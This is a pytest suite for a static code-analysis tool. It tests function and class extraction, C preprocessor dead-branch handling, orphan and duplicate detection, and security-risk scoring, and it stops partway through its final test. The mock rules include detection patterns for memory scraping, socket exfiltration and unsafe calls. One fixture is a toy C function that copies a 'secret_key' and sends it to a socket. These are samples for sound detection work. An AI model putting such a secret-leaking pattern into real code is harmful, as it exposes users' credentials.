import logging
import math
import re
from unittest.mock import patch

import pytest

from gitgalaxy.core.detector import StructuralExtractor
from gitgalaxy.core.spatial_correlation import weighted_count
from gitgalaxy.core.spatial_mapper import SpatialMapper

# ==============================================================================
# MOCK HARDWARE CALIBRATION
# ==============================================================================
# We mock the definitions so the pipeline operates deterministically without
# relying on external standards files.

MOCK_LANG_DEFS = {
    "python": {
        "lexical_family": "single_line_only",
        "rules": {
            "func_start": re.compile(r"^[ \t]*def\s+([a-zA-Z_][a-zA-Z0-9_]*)\s*\(", re.M),
            # Epic #3264: calls_out_to now requires an explicit paradigm declaration
            # (the fallback was removed), so the mock must declare one too.
            "calls_out": re.compile(r"\b([a-zA-Z_][a-zA-Z0-9_]*)\s*\("),
            "branch": re.compile(r"\b(if|elif|for|while)\b"),
            "structural_boundaries": re.compile(r"\b(print|return|assign)\b"),
            "ownership": re.compile(r"#\s*Architect:\s*(.*)"),
            "_meta_purpose_line": re.compile(r"^Purpose:\s*(.*)"),
        },
    },
    "assembly": {
        "lexical_family": "single_line_only",
        "rules": {
            "func_start": re.compile(r"^([a-zA-Z0-9_]+):", re.M),
            "branch": re.compile(r"\b(JNE|JEQ|CALL)\b"),
            "structural_boundaries": re.compile(r"\b(MOV|PUSH|POP)\b"),
        },
    },
    "c": {
        "lexical_family": "c_style_comment",
        "rules": {
            "func_start": re.compile(r"^[ \t]*\w+\s+([a-zA-Z_][a-zA-Z0-9_]*)\s*\([^)]*\)\s*\{", re.M),
            "memory_scraping": re.compile(r"\b(memcpy|VirtualRead)\b"),
            "exfiltration_camouflage": re.compile(r"\b(send|socket)\b"),
            "high_risk_execution": re.compile(r"\b(strcpy|gets|system)\b"),
            "safety": re.compile(r"\b(strncpy|fgets)\b"),
            "io": re.compile(r"request_get"),
            "concurrency": re.compile(r"std::thread"),
            "state_mutation": re.compile(r"shared_state"),
            "sync_locks": re.compile(r"mutex_lock"),
            "memory_alloc": re.compile(r"malloc"),
            "cleanup": re.compile(r"free"),
        },
    },
    "sql": {
        "lexical_family": "single_line_only",
        "rules": {"io": re.compile(r"\b(SELECT|INSERT|UPDATE|DELETE)\b", re.I)},
    },
    "shell": {
        "lexical_family": "single_line_only",
        "rules": {
            "branch": re.compile(r"\b(if|case|for|while)\b"),
            "structural_boundaries": re.compile(r"\b(echo|export|source)\b"),
        },
    },
    "ruby": {
        "lexical_family": "single_line_only",
        "rules": {
            "branch": re.compile(r"(?<![:.])\b(if|unless|case|while|until)\b(?!:)"),
            "structural_boundaries": re.compile(r"(?<![:.])\b(puts|require|include)\b(?!:)"),
        },
    },
    "typescript": {
        "lexical_family": "c_style_comment",
        "rules": {},
    },
}


# ==============================================================================
# TEST 2: SPATIAL THREAT CORRELATION (The AppSec Sensor)
# ==============================================================================
def test_detector_spatial_appsec_correlation():
    """
    Proves the Spatial Map correctly amplifies penalties when an attacker reads
    memory and sends it out to a socket within a 200-character blast radius.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "void malicious_exfiltration_func() {\n"
        "    char buffer[100];\n"
        "    memcpy(buffer, secret_key, 100);  // Trigger: memory_scraping\n"
        "    send(socket, buffer, 100, 0);     // Trigger: exfiltration_camouflage\n"
        "}\n"
    )

    result = opt_detector.splice(code, "")

    # A single memory_scraping hit is recorded as 1 (#2813: a count is a count).
    # The AppSec x100 multiplier lives in the weighted view: >= 100 there.
    assert result["equations"]["memory_scraping"] == 1, "Recorded memory_scraping must be the raw hit count (#2813)"
    assert result["mitigation_telemetry"]["amplified_exfiltration"] == 1, "Failed to log the exfiltration tally!"
    assert weighted_count(result["equations"], result["mitigation_telemetry"], "memory_scraping") >= 100, (
        "Spatial correlation failed to multiply the threat penalty in the weighted view!"
    )


def test_detector_exfiltration_check_does_not_cross_function_boundaries():
    """
    Regression test for #102: the Exfiltration Distance Check was the one
    correlate() pair #346/#348 missed when they scoped the other six to real
    function boundaries -- it kept running flat/unscoped in coding_analysis()
    until now. A memory read in one function and a socket send in a
    DIFFERENT, unrelated function must not correlate just because they're
    within the old flat 200-char radius.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "void reads_memory() {\n"
        "    memcpy(buffer, secret_key, 100);\n"
        "}\n"
        "\n"
        "void sends_elsewhere() {\n"
        "    send(socket, other_buffer, 100, 0);\n"
        "}\n"
    )

    result = opt_detector.splice(code, "")

    assert result["equations"]["memory_scraping"] == 1, (
        "A socket send in a DIFFERENT function must not amplify this memory read -- "
        "cross-function exfiltration correlation regressed!"
    )
    assert result["mitigation_telemetry"].get("amplified_exfiltration", 0) == 0


def test_detector_silencer_region():
    """
    Proves the Spatial Map correctly neutralizes danger signals if a safety wrapper
    exists within the 500-character silencer radius.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = "void safe_wrapper() {\n    strcpy(dest, src);\n    strncpy(dest, src, sizeof(dest));\n}\n"

    result = opt_detector.splice(code, "")
    # The danger (strcpy) and the silencer (strncpy) sit in code: a name in a comment is not a hit
    # (the `outside_literals` default masks comments and strings; this test hands splice raw code).
    # The spatial math tallies the mitigation; the recorded count stays the raw hit
    # (#2813) and the score layer nets it out through weighted_count().
    assert result["equations"]["high_risk_execution"] == 1, "Recorded count must stay the raw hit (#2813)"
    assert result["mitigation_telemetry"]["mitigated_danger"] >= 1, "Silencer region failed to tally the mitigation!"
    assert weighted_count(result["equations"], result["mitigation_telemetry"], "high_risk_execution") == 0, (
        "Silencer region failed to dampen the danger signal in the weighted view!"
    )


# ==============================================================================
# TEST 3: THE ANTI-REDOS SHIELD
# ==============================================================================
def test_detector_anti_redos_line_limiter():
    """
    Proves that a catastrophic 2000+ character line (e.g., base64 blob) is safely
    blanked out to protect the multiprocessing pool, while preserving the LOC count.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)

    # Generate a 2500 character string
    massive_blob = "A" * 2500
    code = f"def parse_blob():\n    payload = '{massive_blob}'\n    return payload\n"

    # If the shield fails, the regex engine might hang. If it succeeds, it finishes instantly.
    result = opt_detector.splice(code, "")

    assert len(result["functions"]) == 1
    assert result["functions"][0]["name"] == "parse_blob"
    assert result["functions"][0]["coding_loc"] == 3, "Anti-ReDoS shield destroyed the physical line count!"


# ==============================================================================
# TEST 4: MODE E (TERMINATOR CLEAVING)
# ==============================================================================
def test_detector_terminator_cleaving():
    """
    Proves Mode E correctly chops SQL payloads by terminators (;) rather than
    braces or indentation scopes.
    """
    opt_detector = StructuralExtractor("sql", MOCK_LANG_DEFS)
    code = "SELECT * FROM users\nWHERE active = 1;\n\nUPDATE audit_log\nSET viewed = 1\nWHERE id = 55;\n"

    # Mode E requires specific handshake routing inside the engine
    with patch("gitgalaxy.core.detector.ScopeParsingRegistry.get_mode", return_value="mode_e"):
        result = opt_detector.splice(code, "")

        assert len(result["functions"]) >= 2, "Mode E failed to cleave the file into distinct blocks!"

        func_names = [f["name"] for f in result["functions"]]
        assert any("SELECT" in name for name in func_names), "Failed to ignite the SELECT block!"
        assert any("UPDATE" in name for name in func_names), "Failed to ignite the UPDATE block!"


def test_detector_class_extraction_and_state_entanglement():
    """
    Proves the engine accurately bounds OOP entities, links internal methods,
    and calculates State Entanglement without full AST parsing.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = (
        "class UserManager:\n"
        "    def __init__(self):\n"
        "        self.users = []\n"  # Hits 'state_mutation' (mutation)
        "    def add_user(self, user, role):\n"  # 2 args
        "        self.users.append(user)\n"  # Hits 'state_mutation'
        "        print(role)\n"
    )

    # Mocking a flux rule for testing state entanglement
    MOCK_LANG_DEFS["python"]["rules"]["state_mutation"] = re.compile(r"\b(append|users\s*=)\b")

    result = opt_detector.splice(code, "")

    assert len(result["classes"]) == 1, "Failed to extract the class boundary!"

    cls = result["classes"][0]
    assert cls["name"] == "UserManager"
    assert cls["method_count"] == 2, "Failed to spatially link methods to the parent class!"
    assert cls["state_entanglement"] > 0.0, "State entanglement failed to register mutations!"


def test_detector_nested_class_does_not_truncate_outer_scope_braces():
    """
    #1040: the class-scoping logic used to end a class's scope at the
    *next* class-declaration match, so a nested class's own `class` keyword
    truncated its enclosing class's scope early -- silently dropping every
    method declared after the nested class from the outer class's
    method_count. Verifies brace-depth tracking fixes this for brace-style
    languages, and that the nested class's own method isn't double-counted
    into the outer class too.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "class Outer {\n"
        "    void method1() { }\n"
        "\n"
        "    class Inner {\n"
        "        void innerMethod() { }\n"
        "    }\n"
        "\n"
        "    void method2() { }\n"
        "}\n"
    )

    result = opt_detector.splice(code, "")

    classes_by_name = {c["name"]: c for c in result["classes"]}
    assert set(classes_by_name) == {"Outer", "Inner"}, "Failed to extract both the outer and nested class!"

    assert classes_by_name["Outer"]["method_count"] == 2, (
        "method2 (declared after the nested class) was dropped from Outer's method_count!"
    )
    assert classes_by_name["Inner"]["method_count"] == 1

    outer_methods = [f["name"] for f in result["functions"] if f.get("parent_class_name") == "Outer"]
    assert "innerMethod" not in outer_methods, "Inner's method was double-counted into Outer's method list!"


def test_detector_nested_class_does_not_truncate_outer_scope_indentation():
    """
    Same #1040 regression, for indentation-scoped languages (Python): a
    nested class's dedent-tracked scope must not truncate the outer
    class's own scope the way the old flat "next class match" boundary did.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = (
        "class Outer:\n"
        "    def method1(self):\n"
        "        pass\n"
        "\n"
        "    class Inner:\n"
        "        def inner_method(self):\n"
        "            pass\n"
        "\n"
        "    def method2(self):\n"
        "        pass\n"
    )

    result = opt_detector.splice(code, "")

    classes_by_name = {c["name"]: c for c in result["classes"]}
    assert set(classes_by_name) == {"Outer", "Inner"}, "Failed to extract both the outer and nested class!"

    assert classes_by_name["Outer"]["method_count"] == 2, (
        "method2 (declared after the nested class) was dropped from Outer's method_count!"
    )
    assert classes_by_name["Inner"]["method_count"] == 1

    outer_methods = [f["name"] for f in result["functions"] if f.get("parent_class_name") == "Outer"]
    assert "inner_method" not in outer_methods, "Inner's method was double-counted into Outer's method list!"


def test_detector_sqlite_class_start_named_extraction():
    """
    sqlite is wired into `_CLASS_START_NAMED_EXTRACTION_LANGS` (verified against
    universal-ctags' `t` kind via the tri-comparison ledger, since sqlite has no
    tree-sitter grammar). Proves `CREATE TABLE` lands real table names in
    `classes` -- previously the generic fallback regex (`class|struct|interface|
    trait|enum`) could never match `CREATE TABLE`, so sqlite's class list was
    permanently empty despite its own epic #813/#836 `class_start` regex working.
    Also proves the three SQLite quoted-identifier styles ("x", `x`, [x]) and a
    schema qualifier are stripped to the bare identifier the way ctags, SQLite
    itself, and every downstream consumer name the table.
    """
    from gitgalaxy.standards.language_standards import LANGUAGE_DEFINITIONS

    sql_detector = StructuralExtractor("sqlite", LANGUAGE_DEFINITIONS)
    code = (
        "BEGIN;\n"
        "CREATE TABLE releases (version FLOAT PRIMARY KEY);\n"
        'CREATE TABLE "source_message" (id INTEGER PRIMARY KEY);\n'
        "CREATE TABLE `message` (id INTEGER PRIMARY KEY);\n"
        "CREATE TABLE [audit log] (id INTEGER PRIMARY KEY);\n"
        "CREATE TABLE main.users (id INTEGER PRIMARY KEY);\n"
        "CREATE VIRTUAL TABLE searchindex USING fts5(content);\n"
        "COMMIT;\n"
    )

    result = sql_detector.splice(code_stream=code, comment_stream="", confidence=1.0)
    names = {c["name"] for c in result["classes"]}

    assert names == {
        "releases",
        "source_message",
        "message",
        "audit log",
        "users",
        "searchindex",
    }, f"sqlite CREATE TABLE names not cleanly extracted: {sorted(names)}"


def test_detector_atomic_literal_shield():
    """
    Proves the _apply_literal_shield safely blanks complex strings and heredocs
    without destroying physical line geometries.
    """
    opt_detector = StructuralExtractor("ruby", MOCK_LANG_DEFS)
    code = (
        "def query_database\n"
        "  sql = <<-SQL\n"
        "    SELECT * FROM users\n"
        "    WHERE active = true;\n"
        "    def fake_function_inside_string\n"
        "  SQL\n"
        "end\n"
    )

    # Access the shield directly
    safe_code = opt_detector._apply_literal_shield(code, "ruby")

    assert "def fake_function_inside_string" not in safe_code, "Shield failed to mask heredoc contents!"
    assert safe_code.count("\n") == code.count("\n"), "Shield altered the physical line count!"


def test_detector_orphan_and_duplicate_logic():
    """
    Proves the engine accurately identifies uncalled (orphan) functions
    and duplicated function definitions within a single file, and that both
    counts are aggregated into equations (unreferenced_by_name / duplicate_logic).
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = (
        "def active_helper():\n"
        "    return True\n"
        "\n"
        "def forgotten_orphan():\n"
        "    pass\n"
        "\n"
        "def repeated_name():\n"
        "    pass\n"
        "\n"
        "def repeated_name():\n"
        "    pass\n"
        "\n"
        "def main_process():\n"
        "    if active_helper():\n"
        "        print('Running')\n"
    )

    result = opt_detector.splice(code, "")

    # active_helper is used, forgotten_orphan is not, main_process is the entry point
    orphans = [f["name"] for f in result["functions"] if f.get("usage_status") == 1]
    duplicates = [f["name"] for f in result["functions"] if f.get("usage_status") == 2]

    assert "forgotten_orphan" in orphans, "Failed to flag the unused function as an orphan!"
    assert "active_helper" not in orphans, "Falsely flagged an active function as an orphan!"
    assert duplicates.count("repeated_name") == 2, "Failed to flag both definitions of the duplicated function name!"

    # forgotten_orphan and main_process (never called, name > 3 chars) both flag as orphans.
    assert result["equations"].get("unreferenced_by_name", 0) == len(orphans), (
        "orphan_count was not aggregated into equations['unreferenced_by_name']!"
    )
    assert result["equations"].get("duplicate_logic", 0) == 2, (
        "duplicate_count was not aggregated into equations['duplicate_logic']!"
    )


def test_detector_duplicate_logic_is_scope_blind_to_shadowed_same_name_helpers():
    """
    Regression test for #1498: two functions sharing a name but with distinct
    bodies (e.g. a `go` helper reused across unrelated where/let scopes) must
    NOT be flagged as duplicate logic just because the name collides -- only
    genuinely repeated (same name AND same normalized body) definitions should.
    """
    opt_detector = StructuralExtractor("python", MOCK_LANG_DEFS)
    code = (
        "def go():\n"
        "    return 1\n"
        "\n"
        "def go():\n"
        "    return 2\n"
        "\n"
        "def repeated_name():\n"
        "    pass\n"
        "\n"
        "def repeated_name():\n"
        "    pass\n"
    )

    result = opt_detector.splice(code, "")

    duplicates = [f["name"] for f in result["functions"] if f.get("usage_status") == 2]

    assert duplicates.count("go") == 0, "Same-named functions with different bodies were falsely flagged as duplicates!"
    assert duplicates.count("repeated_name") == 2, "Genuinely repeated same-name/same-body functions were not flagged!"
    assert result["equations"].get("duplicate_logic", 0) == 2, (
        "duplicate_count should only include the true duplicate pair, not the shadowed 'go' helpers!"
    )


def test_detector_orphan_census_excludes_synthetic_slicer_names():
    """
    Regression test for #2547: languages sliced by Mode D (_slice_by_keywords) or
    Mode E (_slice_by_terminator) synthesize bucket names for structural chunks that
    were never real, callable functions -- Mode D's "__global_context__" for
    top-level loose code sitting before the first real scope, and Mode E's
    "<KEYWORD>_Statement"/"Declarative_Block" per-statement buckets for SQL. These
    must never be eligible for orphan/duplicate classification: a synthetic name can
    never legitimately appear a second time in the file, so without this exclusion
    they were ALWAYS flagged "orphaned", inflating unreferenced_by_name with non-function
    shapes instead of real dead code.
    """
    # Mode D: shell. `. ./b.sh` is real top-level code (not a comment) preceding the
    # first function -- gets bucketed into a synthetic "__global_context__" satellite.
    shell_detector = StructuralExtractor("shell", MOCK_LANG_DEFS)
    shell_code = (
        ". ./b.sh\n"
        "\n"
        "active_helper() {\n"
        "    echo hi\n"
        "}\n"
        "\n"
        "forgotten_orphan() {\n"
        "    echo bye\n"
        "}\n"
        "\n"
        "main_process() {\n"
        "    active_helper\n"
        "}\n"
    )
    shell_result = shell_detector.splice(shell_code, "")
    shell_names = [f["name"] for f in shell_result["functions"]]
    assert "__global_context__" in shell_names, "Test setup didn't reproduce the synthetic bucket -- fixture drifted"

    synthetic_flagged = [
        f["name"] for f in shell_result["functions"] if f["name"] == "__global_context__" and f.get("usage_status") != 0
    ]
    assert synthetic_flagged == [], "__global_context__ (non-function slicer bucket) was flagged as orphan/duplicate!"

    real_orphans = [f["name"] for f in shell_result["functions"] if f.get("usage_status") == 1]
    assert set(real_orphans) == {"forgotten_orphan", "main_process"}, f"Real orphan detection regressed: {real_orphans}"
    assert shell_result["equations"].get("unreferenced_by_name", 0) == 2, (
        "unreferenced_by_name should count only the 2 real uncalled functions, not the synthetic bucket!"
    )

    # Mode E: sql. Every top-level statement becomes its own satellite, named
    # generically from its leading keyword ("SELECT_Statement", "CREATE_Statement",
    # ...) -- never a real captured identifier, so none should be orphan-eligible.
    sql_detector = StructuralExtractor("sql", MOCK_LANG_DEFS)
    sql_code = "SELECT * FROM users;\nINSERT INTO users (id) VALUES (1);\nCREATE INDEX idx_users_id ON users (id);\n"
    sql_result = sql_detector.splice(sql_code, "")
    sql_names = [f["name"] for f in sql_result["functions"]]
    assert any(name.endswith("_Statement") for name in sql_names), (
        "Test setup didn't reproduce Mode E's synthetic per-statement bucket -- fixture drifted"
    )

    assert all(f.get("usage_status") == 0 for f in sql_result["functions"]), (
        f"A synthetic Mode E statement bucket was flagged as orphan/duplicate: {sql_result['functions']}"
    )
    assert sql_result["equations"].get("unreferenced_by_name", 0) == 0, (
        "unreferenced_by_name should be 0 -- SQL statements have no real callable names to be orphaned!"
    )


def test_detector_c_macro_dead_branch_shield():
    """
    Pins that a statically-dead C preprocessor branch is not counted (#2814).

    `detector._blank_dead_preproc_branches` blanks the body of `#if 0` (and the
    dead side of `#if 1`) before the rule loop in `coding_analysis`, so a
    `strcpy` inside a dead branch reaches neither the file-level counts nor the
    per-function `hit_vector`. This mirrors the `#1720` macro shield that
    already prunes dead branches for function-boundary detection -- before
    #2814 the two paths disagreed and the dead `strcpy` was counted.

    An UNKNOWN condition (`#if defined(DEBUG_MODE)`) keeps both branches, since
    the engine cannot decide it without a macro table -- so the same `strcpy`
    is still counted there, exactly like live code.

    (Before #2813 this test asserted 0 for the wrong reason: the live `#else`
    `strncpy` tallied a `mitigated_danger` and the Silencer Region subtracted it
    in place. `strncpy` is not a `strcpy` substring in MOCK_LANG_DEFS, so with
    the dead branch blanked the raw `high_risk_execution` is a clean 0 -- no
    hit to mitigate -- rather than a mitigated 1.)
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code_dead = (
        "void system_init() {\n"
        "#if 0\n"
        "    int fake_danger = strcpy(dest, src);\n"
        "#else\n"
        "    int safe_ops = strncpy(dest, src, 10);\n"
        "#endif\n"
        "}\n"
    )
    code_unknown = code_dead.replace("#if 0", "#if defined(DEBUG_MODE)")

    # #if 0: the strcpy is in a statically-dead branch -- blanked, not counted.
    dead = opt_detector.splice(code_dead, "")
    assert dead["equations"]["high_risk_execution"] == 0, (
        "#if 0: the dead branch is blanked before counting -- no raw hit (#2814)"
    )
    assert "high_risk_execution" not in dead["threat_locations"], "#if 0: no high_risk_execution location survives"
    assert dead["functions"][0]["hit_vector"].get("high_risk_execution", 0) == 0, (
        "#if 0: the per-function hit_vector inherits the blanked stream too"
    )
    assert dead["mitigation_telemetry"].get("mitigated_danger", 0) == 0, "#if 0: nothing left to mitigate"
    assert weighted_count(dead["equations"], dead["mitigation_telemetry"], "high_risk_execution") == 0

    # #if defined(X): unknown condition -> both branches stay live and counted.
    unknown = opt_detector.splice(code_unknown, "")
    assert unknown["equations"]["high_risk_execution"] == 1, (
        "#if defined: an undecidable condition keeps both branches -- the strcpy is counted"
    )
    assert unknown["threat_locations"]["high_risk_execution"] == [3], "#if defined: the hit is the strcpy on line 3"
    assert unknown["functions"][0]["hit_vector"].get("high_risk_execution", 0) == 1
    assert unknown["mitigation_telemetry"]["mitigated_danger"] == 1, "#if defined: same-function strncpy silences it"
    assert weighted_count(unknown["equations"], unknown["mitigation_telemetry"], "high_risk_execution") == 0


def test_detector_c_macro_dead_branch_nesting_and_else():
    """
    Locks down `_blank_dead_preproc_branches` on the tricky shapes (#2814):
    a dead `#if 0` nested inside a live `#if 1`, the dead side of `#if 1`/`#else`,
    an `#ifndef` header guard (unknown -> both sides live), and a live directive
    left untouched. Only the genuinely dead calls must vanish from the count.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "void f() {\n"
        "#if 1\n"
        "    strcpy(a, b);\n"  # LIVE (line 3) -> counted
        "#if 0\n"
        "    gets(buf);\n"  # DEAD, nested inside live (line 5) -> dropped
        "#endif\n"
        "#else\n"
        "    system(x);\n"  # DEAD, #if 1 else (line 8) -> dropped
        "#endif\n"
        "}\n"
        "#ifndef GUARD\n"
        "void g() { strcpy(c, d); }\n"  # header guard = unknown -> LIVE (line 12)
        "#endif\n"
    )
    result = opt_detector.splice(code, "")
    assert result["equations"]["high_risk_execution"] == 2, (
        "only the two live strcpy hits survive; nested #if 0 gets() and #if 1-else system() are dropped"
    )
    assert result["threat_locations"]["high_risk_execution"] == [3, 12], "hits are the live strcpy on lines 3 and 12"


def _c_macro_fn(name):
    """A small C function in the shape MOCK_LANG_DEFS' c `func_start` matches (#1720 tests)."""
    return f"void {name}(int n) {{\n    return;\n}}\n"


def _c_macro_function_names(code):
    return [f["name"] for f in StructuralExtractor("c", MOCK_LANG_DEFS).splice(code, "")["functions"]]


@pytest.mark.parametrize(
    "opener",
    ["#ifdef USE_FAST_PATH", "#ifndef USE_FAST_PATH", "#if USE_FAST_PATH", "#if defined(USE_FAST_PATH) && !NDEBUG"],
)
def test_detector_c_macro_unknown_condition_keeps_else_branch_function(opener):
    """
    #1720: the macro shield used to assume the first branch of every
    `#if`/`#ifdef`/`#ifndef` was the live one and blank the whole `#else` side,
    so an implementation living only in `#else` was never found. An unknown
    condition (macro name, `defined(X)`, an expression, any `#ifdef`/`#ifndef`)
    now keeps both branches, and both functions are extracted with their own
    line spans.
    """
    code = f"{opener}\n" + _c_macro_fn("fast_impl") + "#else\n" + _c_macro_fn("portable_impl") + "#endif\n"
    result = StructuralExtractor("c", MOCK_LANG_DEFS).splice(code, "")
    spans = {f["name"]: (f["start_line"], f["end_line"]) for f in result["functions"]}
    assert spans == {"fast_impl": (2, 4), "portable_impl": (6, 8)}, (
        f"{opener}: the #else implementation must survive an undecidable condition, got {spans}"
    )


@pytest.mark.parametrize(
    ("opener", "expected"),
    [
        ("#if 0", "else_impl"),
        ("#if false", "else_impl"),
        ("#if (0)", "else_impl"),
        ("#if 0x0", "else_impl"),
        ("#if 1", "first_impl"),
        ("#if true", "first_impl"),
        ("#if ((1))", "first_impl"),
        ("#if 2UL", "first_impl"),
    ],
)
def test_detector_c_macro_static_condition_hides_dead_branch_function(opener, expected):
    """
    #1720: a statically false `#if` hides its first branch and leaves `#else`
    live; a statically true one keeps its first branch and hides `#else`.
    """
    code = f"{opener}\n" + _c_macro_fn("first_impl") + "#else\n" + _c_macro_fn("else_impl") + "#endif\n"
    names = _c_macro_function_names(code)
    assert names == [expected], f"{opener}: only {expected} is in a live branch, got {names}"


def test_detector_c_macro_elif_chain_function_liveness():
    """
    #1720: each `#elif` starts a new condition for the rest of its chain. A
    statically false branch is skipped without closing the chain; once one
    branch is statically true every later `#elif`/`#else` is dead; unknown
    branches stay live alongside the rest.
    """
    decided_chain = (
        "#if 0\n"
        + _c_macro_fn("zero_impl")  # dead: #if 0
        + "#elif 1\n"
        + _c_macro_fn("one_impl")  # live: first statically true branch
        + "#elif HAVE_OTHER\n"
        + _c_macro_fn("other_impl")  # dead: an earlier branch was true
        + "#else\n"
        + _c_macro_fn("fallback_impl")  # dead: an earlier branch was true
        + "#endif\n"
    )
    assert _c_macro_function_names(decided_chain) == ["one_impl"], "#elif 1 takes the chain; the rest is dead"

    open_chain = (
        "#if HAVE_SSE\n"
        + _c_macro_fn("sse_impl")  # live: unknown
        + "#elif 0\n"
        + _c_macro_fn("never_impl")  # dead: statically false
        + "#elif defined(HAVE_NEON)\n"
        + _c_macro_fn("neon_impl")  # live: unknown
        + "#else\n"
        + _c_macro_fn("scalar_impl")  # live: nothing earlier was statically true
        + "#endif\n"
    )
    assert _c_macro_function_names(open_chain) == ["sse_impl", "neon_impl", "scalar_impl"], (
        "unknown #if/#elif branches and the #else stay live; only the #elif 0 branch is dead"
    )


def test_detector_c_macro_nested_blocks_inside_dead_region_stay_dead():
    """
    #1720: inside a dead region everything stays dead until the enclosing
    block's `#endif`, whatever a nested block's own condition says -- a nested
    `#if 1`, its `#else`, and a nested `#ifdef` cannot revive code. A nested
    `#endif` closes only its own block, so the outer `#else` is still found.
    """
    code = (
        "#if 0\n"
        "#if 1\n"
        + _c_macro_fn("nested_true_impl")
        + "#else\n"
        + _c_macro_fn("nested_else_impl")
        + "#endif\n"
        + "#ifdef FEATURE\n"
        + _c_macro_fn("nested_ifdef_impl")
        + "#endif\n"
        + _c_macro_fn("outer_dead_impl")
        + "#else\n"
        + _c_macro_fn("outer_live_impl")
        + "#endif\n"
    )
    assert _c_macro_function_names(code) == ["outer_live_impl"], "nothing nested in #if 0 revives; #else is live"

    # The dead #else side of a live #if 1 is just as dead for its nested #if 0 / #else.
    live_outer = (
        "#if 1\n"
        + _c_macro_fn("kept_impl")
        + "#else\n"
        + "#if 0\n"
        + _c_macro_fn("inner_zero_impl")
        + "#else\n"
        + _c_macro_fn("inner_else_impl")
        + "#endif\n"
        + "#endif\n"
    )
    assert _c_macro_function_names(live_outer) == ["kept_impl"], "an #else nested in a dead region stays dead"


def test_detector_c_macro_directive_keywords_are_whole_words():
    """
    #1720: directives are recognised by whole keyword. `#if(0)` (no space),
    `#  if` (blanks after `#`) and a condition followed by a comment are all
    `#if 0`; `#ifdef`/`#ifndef` are openers of their own (not `#if def...`), so
    their `#endif` closes only them and the enclosing `#if 1`'s `#else` stays
    dead; `#endif` is never taken for `#else`/`#elif`.
    """
    for opener in ("#if(0)", "#  if 0", "#\tif 0 // disabled", "#if /* off */ 0 /* for now */"):
        code = f"{opener}\n" + _c_macro_fn("hidden_impl") + "#else\n" + _c_macro_fn("shown_impl") + "#endif\n"
        names = _c_macro_function_names(code)
        assert names == ["shown_impl"], f"{opener!r} is a static #if 0, got {names}"

    code = (
        "#if 1\n"
        "#ifdef FEATURE\n"
        + _c_macro_fn("feature_impl")
        + "#endif\n"
        + "#ifndef FEATURE\n"
        + _c_macro_fn("no_feature_impl")
        + "#endif\n"
        + _c_macro_fn("after_impl")
        + "#else\n"
        + _c_macro_fn("dead_else_impl")
        + "#endif\n"
    )
    assert _c_macro_function_names(code) == ["feature_impl", "no_feature_impl", "after_impl"], (
        "#ifdef/#ifndef open their own blocks; the #if 1's #else remains dead"
    )


def test_detector_c_macro_count_path_blanking_keeps_markers_and_length():
    """
    #2814: `_blank_dead_preproc_branches` blanks only dead lines (including a
    dead multi-line `#define` and its continuation), keeps the live branch
    markers and live directives verbatim, and preserves length and line
    endings (CRLF included) so every offset stays valid.
    """
    detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = (
        "#include <string.h>\r\n"
        "#if 0\r\n"
        "#define COPY(a, b) \\\r\n"
        "    strcpy(a, b)\r\n"
        "#elif KEEP\r\n"
        "    strncpy(a, b, 4);\r\n"
        "#endif\r\n"
    )
    blanked = detector._blank_dead_preproc_branches(code, "c")
    assert len(blanked) == len(code)
    assert blanked.split("\r\n") == [
        "#include <string.h>",
        "#if 0",
        " " * len("#define COPY(a, b) \\"),
        " " * len("    strcpy(a, b)"),
        "#elif KEEP",
        "    strncpy(a, b, 4);",
        "#endif",
        "",
    ]
    assert detector._blank_dead_preproc_branches(code, "python") == code, "non-C-family code is untouched"


def test_detector_nested_function_is_counted_as_own_node_braces():
    """
    #1041: the brace-slicing guard used to skip any match whose start fell
    before the previously accepted match's end ("if start_idx < last_end_idx:
    continue"), on the theory that it must already be inside an in-progress
    function. A nested/inner function declaration necessarily starts before
    its enclosing function's end, so that guard silently dropped it instead
    of ever making it its own FunctionNode. Verifies both the outer and the
    nested function are extracted, each with its own independently correct
    (brace-depth-tracked) scope.
    """
    opt_detector = StructuralExtractor("c", MOCK_LANG_DEFS)
    code = "void outer() {\n    void inner() {\n        int x = 1;\n    }\n    inner();\n}\n"

    result = opt_detector.splice(code, "")

    names = [f["name"] for f in result["functions"]]
    assert set(names) == {"outer", "inner"}, "Nested function was silently dropped from extraction!"

    by_name = {f["name"]: f for f in result["functions"]}
    assert (by_name["outer"]["start_line"], by_name["outer"]["end_line"]) == (1, 6)
    assert (by_name["inner"]["start_line"], by_name["inner"]["end_line"]) == (2, 4), (
        "Nested function's own scope wasn't independently brace-depth-bounded!"
    )


# ==============================================================================
# TEST 5: MODE D (SEMANTIC HANDSHAKE STACK)
# ==============================================================================
def test_detector_mode_d_shell_handshake():
    """
    Proves Mode D correctly identifies scope boundaries using semantic keywords
    (if/fi, for/done) instead of braces, and prevents scope bleeding.
    """
    opt_detector = StructuralExtractor("shell", MOCK_LANG_DEFS)
    code = (
        "function backup_db() {\n"
        "    if [ -f $FILE ]; then\n"
        "        echo 'File exists.'\n"
        "    fi\n"
        "    for i in 1 2 3; do\n"
        "        echo $i\n"
        "    done\n"
        "}\n"
    )

    result = opt_detector.splice(code, "")

    assert len(result["functions"]) == 1, "Failed to extract the shell function as a single block!"

    func = result["functions"][0]
    assert func["name"] == "backup_db"
    assert func["coding_loc"] >= 6, "Line counting failed inside the semantic block!"
    assert func["branch_count"] == 2, "Failed to register internal structural branches!"


def test_detector_mode_d_shell_serenity_brace_blocks():
    """
    #2405: SerenityOS `/bin/Shell` uses `if cond { ... }` / `for x in ... { ... }`
    with no `then`/`do`/`fi`/`done`. Both the keyword (+1) and the trailing `{`
    (+1) used to fire while only `}` (-1) closed -- a permanent +1 desync that
    swallowed every later function. The brace-block guard drops the collocated
    keyword so the `{`/`}` pair owns the scope.
    """
    opt_detector = StructuralExtractor("shell", MOCK_LANG_DEFS)
